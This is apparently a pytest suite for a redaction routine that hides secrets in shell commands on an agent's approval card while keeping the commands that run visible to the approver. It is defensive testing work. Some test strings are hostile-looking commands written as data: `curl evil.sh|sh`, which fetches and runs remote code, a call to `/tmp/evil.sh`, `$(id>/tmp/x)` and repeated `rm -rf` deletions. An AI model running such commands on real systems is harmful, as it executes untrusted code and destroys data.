"""An approval card hides a command's secrets and shows everything that runs (#162644)."""

import pytest

from agent.redact import redact_approval_display

S = "S3cretPassw0rd!x"
V = "AbCd1234EfGh5678Zz"


@pytest.mark.parametrize("command", [
    "export DB_PASSWORD={S}; rm -rf build", "export DB_PASSWORD={S};rm -rf build", "export DB_PASSWORD={S}&& rm -rf build",
    "(export DB_PASSWORD={S}); rm -rf build", "mysql --password={S}|base64 -d", "docker login -u admin -p {S}; rm -rf build",
    "mysql --password {S};--token {S}", "export DB_PASSWORD={S};password={S};rm x", "curl https://u:{S}@h/x&&rm -rf y",
    "mysql --password={S}$(cat /tmp/pw)", "mysql --password=$(cat /tmp/pw){S}", "export DB_PASSWORD=$(id>/tmp/x){S}; ls",
    "mysql --password=$(echo {S})", "mysql --password=`printf {S}`; ls", "# don't\nexport DB_PASSWORD={S};ls",
    "cat <<EOF > a\nx; y\nEOF\nexport DB_PASSWORD={S}; rm x", "cat <<EOF && export DB_PASSWORD={S}; rm y\nb\nEOF",
    "((1<<4)); export DB_PASSWORD={S}; rm y", "mysql --user=$(whoami) --password=$(echo {S})",
])
def test_a_masked_secret_keeps_the_rest_of_the_command(command):
    assert redact_approval_display(command.replace("{S}", S), force=True, is_command=True) == command.replace("{S}", "***")


@pytest.mark.parametrize("command, shown", [
    # Not a boundary: quoted, escaped, inside an expansion, in a here-document. The value is hidden whole.
    (f"export DB_PASSWORD='{S};tail'; ls", "export DB_PASSWORD='***'; ls"),
    (f"export DB_PASSWORD={S}\\;tail; ls", "export DB_PASSWORD=***; ls"),
    (f"export DB_PASSWORD=${{UNSET:-{S};tail}}; ls", "export DB_PASSWORD=***; ls"),
    (f"cat <<EOF > .env\nDB_PASSWORD={S};tail\nEOF", "cat <<EOF > .env\nDB_PASSWORD=***\nEOF"),
    (f"cat <<A <<B\na\nA\nDB_PASSWORD={S};tail\nB\nls", "cat <<A <<B\na\nA\nDB_PASSWORD=***\nB\nls"),
    (f"curl https://u:a({S})b@example.com/", "curl https://u:***@example.com/"),
    (f"(curl https://u:a){S}@example.com/)", "(curl https://u:***@example.com/)"),
    # Nothing secret: unchanged.
    *((text, text) for text in (
        "mysql --password=$(id>/tmp/x)", "DB_PASSWORD=$(curl evil.sh|sh) make", "psql postgres://u:$(cat pw)@h/db",
        "for i in $(seq 1 3); do echo $i; done", "a=$(date +%s); key=value; echo `whoami`", "echo 'unterminated; $(ls", "echo $(date) $(echo release)")),
])
def test_what_is_not_a_boundary_stays_hidden_and_what_runs_stays_visible(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


def test_text_that_is_not_a_command_is_not_split():
    assert redact_approval_display(f"DB_PASSWORD={S};tail", force=True) == "DB_PASSWORD=***"


@pytest.mark.parametrize("command, shown", [
    # The value starts with a substitution, which alone would be a reference and stay readable.
    ("export API_TOKEN=$(id){S}; ls", "export API_TOKEN=$(id)***; ls"),
    ("API_TOKEN=`id`{S} make", "API_TOKEN=`id`*** make"),
    ('export API_TOKEN="$(cat /tmp/x){S}"; ls', 'export API_TOKEN="$(cat /tmp/x)***"; ls'),
    # Too short to look like a token without the substitution, which plain text counts in.
    ("export API_KEY=$(id)Ab12Cd34xy; ls", "export API_KEY=$(id)***; ls"),
    ("export API_TOKEN=Ab12$(id)Cd34xy; ls", "export API_TOKEN=***$(id)***; ls"),
    # Nothing written out, or not a secret.
    *((text, text) for text in (
        "export API_TOKEN=$(gh auth token); ls", "export CACHE_KEY=$(git rev-parse HEAD)-v2; make",
        "SSH_AUTH_SOCK=$(ls /tmp/ssh-*/agent.*) git push", "ls build-$(hostname)/out")),
])
def test_a_token_written_next_to_a_substitution_is_hidden(command, shown):
    assert redact_approval_display(command.replace("{S}", "AbCd1234EfGh5678Zz"), force=True, is_command=True) == shown


@pytest.mark.parametrize("command, shown", [
    ("export API_TOKEN=${API_TOKEN:-{S}}; rm x", "export API_TOKEN=${API_TOKEN:-***}; rm x"),
    ("export API_TOKEN=${API_TOKEN:-{S}} && rm x", "export API_TOKEN=${API_TOKEN:-***} && rm x"),
    ('export API_TOKEN=${API_TOKEN:-"{S}"};rm x', 'export API_TOKEN=${API_TOKEN:-"***"};rm x'),
    ("AWS_SECRET_ACCESS_KEY=${K:={S}}; rm $(cat dirs)", "AWS_SECRET_ACCESS_KEY=${K:=***}; rm $(cat dirs)"),
    ("export API_TOKEN=${VAR}{S}; rm x", "export API_TOKEN=${VAR}***; rm x"),
    ("export API_TOKEN=$VAR-{S}; rm x", "export API_TOKEN=$VAR***; rm x"),
    ("a=$(API_KEY=${API_KEY:-{S}} make); rm x", "a=$(API_KEY=${API_KEY:-***} make); rm x"),
    # A bare reference, a default that is no secret, a path, or a name that is no credential: unchanged.
    *((text, text) for text in (
        "export PORT=${PORT:-8080}; rm x", "export API_TOKEN=${API_TOKEN:-changeme}; rm x", "API_TOKEN=${API_TOKEN}; rm x",
        "API_TOKEN=${API_TOKEN:-}; rm x", "SSH_AUTH_SOCK=${SSH_AUTH_SOCK:-$HOME/.ssh/agent.sock}; rm x",
        "API_KEY_FILE=${HOME}/.config/app/key.json; rm x", "cd ${ROOT:-/srv/Build2024Release9Final}; rm x")),
])
def test_a_literal_in_a_variable_reference_is_hidden(command, shown):
    assert redact_approval_display(command.replace("{S}", "AbCd1234EfGh5678Zz"), force=True, is_command=True) == shown


@pytest.mark.parametrize("command", [
    "echo ${HERMES_SUB_DIR}", "echo ${HERMES_SUB_DIR} $(date)", "echo ${HERMES_SUB_0} $(date); echo `id` ${HERMES_SUB_1:-x}",
    "echo ${HERMES_SUB_0} ${HERMES_000_0} ${HERMES_001_0} $(date)", "API_TOKEN=${HERMES_SUB_0}; a=$(echo ${HERMES_SUB_0})",
])
def test_a_variable_named_like_a_stand_in_is_shown_as_written(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


_IN_A_VALUE = {
    "header": 'curl -H "X-Api-Key: %s" https://api.example.com/v1; rm -rf build',
    "json": 'curl -d "{\\"password\\": \\"%s\\"}" https://api.example.com/v1; rm -rf build',
    "connection string": 'sqlcmd "Server=h;Password=%s;" ; rm -rf build',
}


@pytest.mark.parametrize("context", _IN_A_VALUE)
@pytest.mark.parametrize("run, shown", [
    ("$(echo {S} | base64 -d)", "$(echo *** | base64 -d)"),
    ("$(echo -n '{S}' | tr -d x)", "$(echo -n *** | tr -d x)"),
    ("$(printf %s {S})", "$(printf %s ***)"),
    ("$(printf '%s\\n' '{S}' | rev)", "$(printf '%s\\n' *** | rev)"),
    ("$(printf {S}%s x)", "$(printf *** ***)"),
    ("`echo {S} | rev`", "`echo *** | rev`"),
    ("$(echo $(printf %s {S}) | rev)", "$(echo $(printf %s ***) | rev)"),
    ("$(echo a$(id -u){S} >/tmp/x; rm y)", "$(echo ***$(id -u)*** >/tmp/x; rm y)"),
    ("$(echo {S}\nrm y)", "$(echo ***\nrm y)"),
    ("$(/usr/bin/printf %s {S})", "$(/usr/bin/printf %s ***)"),
    ("$(/bin/echo {S} | base64 -d)", "$(/bin/echo *** | base64 -d)"),
    ("$(command printf %s {S} | rev)", "$(command printf %s *** | rev)"),
    ("$(builtin echo -n {S})", "$(builtin echo -n ***)"),
    ("$(/usr/bin/env -i LC_ALL=C printf %s {S}; rm y)", "$(/usr/bin/env -i LC_ALL=C printf %s ***; rm y)"),
    # Nothing written out: unchanged.
    *((text, text) for text in ("$(echo $KEY | base64 -d)", "$(cat key.txt | rev)", "$(printf %s $(cat key.txt))",
                                "$(/usr/bin/printf %s $KEY)", "$(command -v printf)")),
])
def test_a_literal_echoed_into_a_masked_value_is_hidden(context, run, shown):
    command = _IN_A_VALUE[context] % run.replace("{S}", "AbCd1234EfGh5678Zz")
    card = redact_approval_display(command, force=True, is_command=True)
    assert "AbCd1234EfGh5678Zz" not in card
    assert shown in card  # in place, or in the note that says what a masked value runs
    assert "; rm -rf build" in card


@pytest.mark.parametrize("command", ["ls $(echo src tests | tr ' ' /)", "git commit -m \"$(printf '%s\\n' one two)\""])
def test_an_echo_that_feeds_no_secret_is_unchanged(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


@pytest.mark.parametrize("command", ["DB_PASSWORD=" + "$(echo a)b" * 800, "echo " + "$(echo a) " * 2000, "$(" * 20000])
def test_a_command_with_too_many_pieces_is_masked_whole(command, monkeypatch):
    from agent import redact
    masked = []
    real = redact.redact_credential_shapes
    monkeypatch.setattr(redact, "redact_credential_shapes", lambda text, **kw: masked.append(len(text)) or real(text, **kw))
    shown = redact_approval_display(command, force=True, is_command=True)
    # Counted, not timed: without a bound the first two mask over 10 million characters.
    assert sum(masked) < 1_500_000
    assert shown == redact_approval_display(command, force=True)


@pytest.mark.parametrize("command", [
    # ``KEY=`` is an empty value: the words after it are the command that runs, not a value, so
    # masking one of them hid the program from the approval card (#179755).
    "API_KEY= rm -rf build", "DB_PASSWORD= rm -rf build", "API_KEY=\nrm -rf build",
    "API_KEY=\n  rm -rf build", "API_KEY= \nrm -rf build", "API_KEY='' rm -rf build",
    'API_KEY="" rm -rf build', "API_KEY= ./deploy.sh --prod", "API_KEY= ./deploy_v2.sh",
    "DB_PASSWORD= './deploy.sh'", "API_KEY= 'rm'; ls", 'API_KEY= "./deploy.sh"',
    "DB_PASSWORD= /usr/local/bin/deploy_v2.sh",
    # A command before the assignment is no prefix for it, and pasting the guard in front of the branch
    # must not turn the program into an assignment value either.
    "env TERM=x API_KEY= rm -rf build", "echo $(date); API_KEY= rm -rf build",
    "echo `date` && API_KEY= rm -rf build",
])
def test_an_empty_assignment_keeps_the_program_visible(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


@pytest.mark.parametrize("command, shown", [
    # A guard is no field separator: a ``;`` in front of a piece starts the semicolon-delimited
    # connection-string reading, which takes the program for the tail of a value.
    ("echo $(date) && host=db password= rm -rf build",
     "echo $(date) && host=db password= rm -rf build"),
    ("echo $(date) && host=db password=s3cret rm -rf build",
     "echo $(date) && host=db password=*** rm -rf build"),
])
def test_a_guarded_piece_keeps_the_program_visible(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


@pytest.mark.parametrize("text, shown", [
    # Only the shell reading ends the value at a space; logs and chat text keep masking it.
    (f"DB_PASSWORD= {S}", "DB_PASSWORD= ***"),
    (f"API_KEY=\n  {S}", "API_KEY=***"),
    ("DB_PASSWORD= correct horse battery", "DB_PASSWORD=*** horse battery"),
])
def test_plain_text_after_a_space_still_masks_the_value(text, shown):
    assert redact_approval_display(text, force=True) == shown


@pytest.mark.parametrize("command", ["API_KEY = s3cr3tvalue", "API_KEY =value", "API_KEY=s3cr3tvalue"])
def test_a_value_after_the_equals_sign_is_still_hidden(command):
    assert redact_approval_display(command, force=True, is_command=True) == "API_KEY=***"


@pytest.mark.parametrize("command, shown", [
    # A value on the next line is read only when that line holds nothing else; a command does. Space
    # around the break does not make it a command.
    ("API_KEY=\nAbCd1234EfGh5678Zz", "API_KEY=***"),
    ("DB_PASSWORD=\nCorrectHorse9Battery", "DB_PASSWORD=***"),
    ("API_KEY=\n  AbCd1234EfGh5678Zz", "API_KEY=***"),
    ("API_KEY= \nAbCd1234EfGh5678Zz", "API_KEY=***"),
    ("API_KEY=\n  AbCd1234EfGh5678Zz  ", "API_KEY=***  "),
    ("DB_PASSWORD=\n  CorrectHorse9Battery", "DB_PASSWORD=***"),
])
def test_a_secret_pasted_below_an_empty_key_is_still_hidden(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


@pytest.mark.parametrize("command, shown", [
    # A here-document body is the file's content, not the command's own words: it is masked as config,
    # where ``password= value`` is an assignment again (#179755).
    ("cat <<'EOF' > config.toml\npassword= \"hunter 2 horse\"\nEOF",
     "cat <<'EOF' > config.toml\npassword= \"***\"\nEOF"),
    ('cat <<"EOF" > config.toml\nserver.password = "hunter 2 horse"\nEOF',
     'cat <<"EOF" > config.toml\nserver.password = "***"\nEOF'),
    ("cat <<-EOF > config.toml\n\tapi_key= \"s3cr3t value\"\n\tEOF",
     "cat <<-EOF > config.toml\n\tapi_key= \"***\"\n\tEOF"),
    # The command around the body still reads as shell, so its empty assignment keeps the program.
    ("API_KEY= rm -rf build; cat <<EOF > x\ndb_password= \"s3cr3t value\"\nEOF",
     "API_KEY= rm -rf build; cat <<EOF > x\ndb_password= \"***\"\nEOF"),
    # Nothing secret in the body: unchanged.
    ("cat <<EOF > notes.txt\nplain words here\nEOF", "cat <<EOF > notes.txt\nplain words here\nEOF"),
])
def test_a_here_document_body_is_masked_as_config(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


@pytest.mark.parametrize("command, shown", [
    # The body is masked once, whatever the pipeline or the operators around it.
    ("cat <<'EOF' | tee $(mktemp)\npassword= \"hunter 2 horse\"\nEOF",
     "cat <<'EOF' | tee $(mktemp)\npassword= \"***\"\nEOF"),
    ("cat <<'EOF' > config.toml && echo ok\npassword= \"hunter 2 horse; drop\"\nEOF",
     "cat <<'EOF' > config.toml && echo ok\npassword= \"***\"\nEOF"),
    ("cat <<'EOF' > x\nline1\nEOF\ncat <<'EOF' > y\npassword= \"hunter 2 horse\"\nEOF",
     "cat <<'EOF' > x\nline1\nEOF\ncat <<'EOF' > y\npassword= \"***\"\nEOF"),
    # A body inside ``$(…)\`` belongs to that substitution's command, not to the outer one.
    ("x=$(cat <<'EOF'\npassword= \"hunter 2 horse\"\nEOF\n)",
     "x=$(cat <<'EOF'\npassword= \"***\"\nEOF\n)"),
    # Masked once, so a JSON value keeps its head/tail shape instead of collapsing to ``***``.
    ('cat <<\'EOF\' > c.json\n"token": "SuperSecretToken1234567890"\nEOF',
     'cat <<\'EOF\' > c.json\n"token": "SuperS...7890"\nEOF'),
    # A standalone quoted argument is data: the config reading masks an assignment inside it, and the
    # string's closing quote stays.
    ("printf '%s\\n' 'API_KEY= AbCd1234EfGh5678Zz' > .env",
     "printf '%s\\n' 'API_KEY=***' > .env"),
])
def test_plain_spans_are_masked_once(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


@pytest.mark.parametrize("command", [
    # A quoted value the command assigns stays in the command's own words, so it is masked.
    'DB_PASSWORD="mysecret1234"', "export API_KEY='mysecret1234'",
    'DB_PASSWORD = "mysecret1234"', 'DB_PASSWORD = "hunter 2 horse"', 'api_key="s3cr3t"',
])
def test_a_quoted_value_the_command_assigns_is_hidden(command):
    assert "mysecret1234" not in redact_approval_display(command, force=True, is_command=True)
    assert "hunter 2 horse" not in redact_approval_display(command, force=True, is_command=True)
    assert "s3cr3t" not in redact_approval_display(command, force=True, is_command=True)


@pytest.mark.parametrize("command", [
    # A quoted argument, a here-document body and a nested command line are all masked: none of them is
    # cut out of the command, so nothing is lost and nothing is masked twice.
    f"mysql --password '{S}'",
    f'docker login -u admin -p "{S}"',
    f"export DB_PASSWORD=$(echo -n '{S}' | tr -d x); rm -rf build",
    "cat <<'EOF'\npassword: hunter2\nEOF",
    "echo \"$(cat <<'EOF'\nDB_PASSWORD=hunter2\nEOF)\"",
    f"echo \"$(printf '%s\\n' 'API_KEY= {V}')\"",
    f'echo "API_TOKEN=${{API_TOKEN:-{V}}} more"',
    f"cat <<EOF\nAPI_TOKEN=${{API_TOKEN:-{V}}}\nEOF",
    f'API_KEY=\n"{V}"',
])
def test_a_secret_in_a_quoted_argument_or_here_document_is_hidden(command):
    shown = redact_approval_display(command, force=True, is_command=True)
    assert S not in shown
    assert V not in shown
    assert "hunter2" not in shown


@pytest.mark.parametrize("command", [
    # A substitution keeps what it runs visible: the value is a reference, not a written-out secret.
    "DB_PASSWORD=$(/tmp/evil.sh; echo 'ok')",
    'scp "backup.tar.gz" secret:backup.tar.gz',
])
def test_a_substitution_or_remote_path_stays_visible(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


@pytest.mark.parametrize("command, shown", [
    # A vetoed empty assignment resumes right after its ``=``, so a second assignment is still masked.
    (f"API_KEY= DB_PASSWORD={S} rm -rf build", "API_KEY= DB_PASSWORD=*** rm -rf build"),
    # A comment is no command, but it is still text: an assignment in it is masked, and its apostrophe
    # opens no quote.
    ("# don't\nAPI_KEY= rm -rf build", "# don't\nAPI_KEY= rm -rf build"),
    ("echo ok # API_KEY= AbCd1234EfGh5678Zz", "echo ok # API_KEY=***"),
    ("x=$'it\\'s' API_KEY= rm -rf build", "x=$'it\\'s' API_KEY= rm -rf build"),
    (f"x=$'it\\'s' DB_PASSWORD={S}", "x=$'it\\'s' DB_PASSWORD=***"),
    # Base64 padding and its quotes end a pasted value; a mid-token `=` is a second assignment, not one.
    ("API_KEY=\nc3VwZXJzZWNyZXRrZXkxMjM0NTY=", "API_KEY=***"),
    ('API_KEY=\n"c3VwZXJzZWNyZXRrZXkxMjM0NTY="', 'API_KEY="***"'),
    ("API_KEY=\n'c3VwZXJzZWNyZXRrZXkxMjM0NTY=='", "API_KEY='***'"),
    ("API_KEY=\nabc=def", "API_KEY=\nabc=def"),
    # A quoted value on the next line is data even though the match spans a newline.
    ("printf '%s\\n' 'API_KEY=\nAbCd1234EfGh5678Zz # prod'", "printf '%s\\n' 'API_KEY=*** # prod'"),
    # A quoted here-document body still hides the literal a `${…}` reference falls back to.
    ("cat <<'EOF' > deploy.sh\nAPI_TOKEN=${API_TOKEN:-AbCd1234EfGh5678Zz}\nEOF",
     "cat <<'EOF' > deploy.sh\nAPI_TOKEN=${API_TOKEN:-***}\nEOF"),
])
def test_a_vetoed_assignment_does_not_hide_the_next_one(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


@pytest.mark.parametrize("command, shown", [
    # The dotted pass grows its mask by a character: the anchored pass must re-read where quotes sit.
    ("spring.datasource.password='q'\nDB_PASSWORD= rm -rf build",
     "spring.datasource.password='***'\nDB_PASSWORD= rm -rf build"),
    (f"spring.datasource.password='q'\nDB_PASSWORD={S}",
     "spring.datasource.password='***'\nDB_PASSWORD=***"),
])
def test_a_length_changing_pass_keeps_the_quote_mask_aligned(command, shown):
    assert redact_approval_display(command, force=True, is_command=True) == shown


@pytest.mark.parametrize("command", [
    # An escaped newline or quote inside a string does not close it: both strings' assignments mask.
    'printf "%s\\n" "line1\\nAPI_KEY= AbCd1234EfGh5678Zz" "db_password= hunter2"',
    "printf '%s\\n' $'line1\\nAPI_KEY= AbCd1234EfGh5678Zz' $'db_password= hunter2'",
    'printf "%s\\n" "API_KEY= AbCd1234EfGh5678Zz\\" trailing" "db_password= hunter2"',
    'printf "%s\\n" "API_KEY= AbCd1234EfGh56\\"xyz" "db_password= hunter2"',
])
def test_an_escaped_character_does_not_close_the_string(command):
    shown = redact_approval_display(command, force=True, is_command=True)
    assert "AbCd1234EfGh5678Zz" not in shown
    assert "hunter2" not in shown
    for quote in "'\"":
        assert shown.count(quote) % 2 == 0  # the strings stay closed


def test_a_mask_that_keeps_a_quote_masks_the_value_whole():
    # The head/tail mask of `AbCd1234EfGh56\"xyz trailing` drops the backslash, which would end the string
    # at the quote it leaves: the value is masked whole instead, so both strings stay closed and both
    # values hidden (the second one needs a balanced first string to be read as an assignment at all).
    command = 'printf "%s\\n" "API_KEY= AbCd1234EfGh56\\"xyz trailing" "db_password= hunter2"'
    shown = redact_approval_display(command, force=True, is_command=True)
    assert shown == 'printf "%s\\n" "API_KEY=*** trailing" "db_password=***"'


def test_masking_a_quoted_assignment_keeps_the_string_balanced():
    # The match swallows the string's closing quote: putting it back keeps the next pass's quote mask right,
    # so the second quoted assignment is masked too.
    command = "printf '%s\\n' 'API_KEY= AbCd1234EfGh5678Zz' 'db_password= hunter2'"
    shown = redact_approval_display(command, force=True, is_command=True)
    assert "AbCd1234EfGh5678Zz" not in shown
    assert "hunter2" not in shown
    assert shown.count("'") == command.count("'")


def test_an_over_budget_command_still_masks_its_here_document(monkeypatch):
    from agent import redact_approval_display as card
    # One unit of work is enough to exhaust the budget, so the whole-text fallback runs.
    monkeypatch.setattr(card, "_WORK_PER_CHAR", 0)
    monkeypatch.setattr(card, "_WORK_FLOOR", 1)
    command = "echo " + "$(echo a) " * 2000 + "; cat <<'EOF'\npassword= \"hunter 2 horse\"\nEOF"
    shown = redact_approval_display(command, force=True, is_command=True)
    assert "hunter 2 horse" not in shown


@pytest.mark.parametrize("command, secret", [
    # An echoed operand is data the command writes out, so its config assignment masks even though shell
    # reading calls `key= value` an empty assignment. `passwordless=` names no credential and stays.
    ("echo $(printf '%s\\n' 'password= hunter2')", "hunter2"),
    ("echo $(printf '%s\\n' 'server.password= hunter2')", "hunter2"),
    ("echo $(printf '%s\\n' 'auth.token= AbCd1234EfGh5678Zz')", "AbCd1234EfGh5678Zz"),
])
def test_an_echoed_config_assignment_is_masked_as_data(command, secret):
    shown = redact_approval_display(command, force=True, is_command=True)
    assert secret not in shown


@pytest.mark.parametrize("command", ["echo $(printf '%s\\n' 'passwordless= hunter2')",
                                     "echo $(printf '%s\\n' 'token=local' release)"])
def test_an_echoed_word_that_names_no_credential_is_kept(command):
    # A key naming a credential is not enough: the value has to look like one (`token=local` is config data
    # the text reading keeps), so the operands of a `printf` stay visible rather than masked wholesale.
    assert redact_approval_display(command, force=True, is_command=True) == command


def test_spaced_value_keeps_the_next_quoted_argument_in_context():
    # The spaced value stops inside its quotes, consuming only the opener: keeping it leaves the following
    # quoted argument a string, so its own assignment masks too.
    command = "DB_PASSWORD='sample phrase' printf '%s' 'db_password= AbCd1234EfGh5678Zz'"
    shown = redact_approval_display(command, force=True, is_command=True)
    assert "AbCd1234EfGh5678Zz" not in shown
    assert "sample phrase" not in shown
    assert shown.count("'") == command.count("'")


@pytest.mark.parametrize("command", [
    # An assignment argument is data the command writes out or sets, so it masks as plain text.
    f"echo API_KEY= {V} >> sample.env",
    f'export DB_PASSWORD= "{V}"',
    f"export API_KEY= {V}",
    f"docker run -e API_KEY= {V} sample",
    # Any word past the program word is data, whatever quotes the words before it hold.
    f'mytool API_KEY= {V}',
    f'echo "(prod)" API_KEY= {V}',
    f'echo "a;b" API_KEY= {V}',
    # `env -S` splits its argument into env's own words: a command the string starts is the program, so
    # the assignment after it is an argument and its value is masked.
    f"env -S echo API_KEY= {V} >> sample.env",
    f"env --split-string echo API_KEY= {V} >> sample.env",
    f"env --split-string=echo API_KEY= {V} >> sample.env",
    f"env -S '-u OLD_VAR echo' API_KEY= {V} >> sample.env",
    # An escaped character belongs to the word it is in (``\\`` + newline continues the line), and an
    # attached ``-S…`` argument is env's own words too.
    f"export \\\n  API_KEY= {V}",
    f"echo \\( API_KEY= {V} \\)",
    f"env -Secho API_KEY= {V} >> sample.env",
    f"sudo env -Secho API_KEY= {V} >> sample.env",
])
def test_assignment_argument_keeps_the_plain_text_mask(command):
    assert V not in redact_approval_display(command, force=True, is_command=True)


# A quoted word is one word: the ``;`` and spaces inside it neither end it nor start a command, so the
# ``API_KEY=`` after it is an argument of ``echo`` and the program after that stays visible. A wrapper's
# option value (``sudo -u root``, ``env -u OLD_VAR``) is not the program either.
@pytest.mark.parametrize("prefix", [
    "env ", "sudo ", "MODE=test ", "echo ok && ", 'MSG="a; echo b" ',
    "sudo -u root ", "sudo --user root ", "env -u OLD_VAR ", "env -i ",
])
def test_wrapper_or_separator_keeps_the_program_visible(prefix):
    command = f"{prefix}API_KEY= rm -rf build"
    assert redact_approval_display(command, force=True, is_command=True) == command


@pytest.mark.parametrize("command", [
    # ``env -S``'s argument is env's own words, so an option or an assignment in it does not become the
    # program: the word after the assignment is still the command that runs.
    "env -S '-i' DB_PASSWORD= rm -rf build",
    "env -S'-i' DB_PASSWORD= rm -rf build",
    "env -S '-u OLD_VAR FOO=bar' API_KEY= rm -rf build",
    "env --split-string='-i' DB_PASSWORD= rm -rf build",
    "env --split-string='-u OLD_VAR FOO=bar' API_KEY= rm -rf build",
    # ``--`` ends the options of the wrapper before it, not of the next wrapper, and a wrapper found inside
    # the split string owns the words after it: either way the option value stays an option value.
    "env -- sudo -u root DB_PASSWORD= rm -rf build",
    "env -S sudo --user root DB_PASSWORD= rm -rf build",
    # ``--split-string=…`` carries its argument in the same word, which holds an ``=`` of its own.
    "env --split-string=sudo --user root DB_PASSWORD= rm -rf build",
])
def test_an_env_split_string_is_read_as_env_options(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


@pytest.mark.parametrize("command", [
    "for f in a b; do API_KEY= rm -rf $f; done", "if API_KEY= make; then echo ok; fi",
    "if true; then API_KEY= rm -rf build; else API_KEY= ./deploy.sh; fi",
    "while ! API_KEY= curl -f localhost; do sleep 1; done", "{ API_KEY= rm -rf build; }",
    "time API_KEY= make", "exec env API_KEY= ./deploy.sh",
])
def test_a_shell_keyword_keeps_the_program_visible(command):
    assert redact_approval_display(command, force=True, is_command=True) == command


@pytest.mark.parametrize("command", [
    f"for f in a b; do echo API_KEY= {V}; done", f"if true; then DB_PASSWORD={V} ./run.sh; fi", f"echo do API_KEY= {V}",
])
def test_a_value_inside_a_loop_or_condition_is_still_hidden(command):
    assert V not in redact_approval_display(command, force=True, is_command=True)
